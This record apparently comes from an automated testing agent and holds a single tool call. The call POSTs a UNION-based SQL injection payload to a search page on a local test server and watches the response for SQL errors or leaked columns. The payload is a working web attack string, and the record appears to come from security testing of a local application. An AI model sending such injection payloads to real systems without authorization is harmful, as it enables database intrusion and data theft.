# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 response returned; watch for SQL error or result table with numbers","directly_call_identifier":"test_sqli_union_select","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"search=test' UNION SELECT 1,2,3--","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"},"next_movements":[{"id":"test_sqli","op":"doing"}]}
```

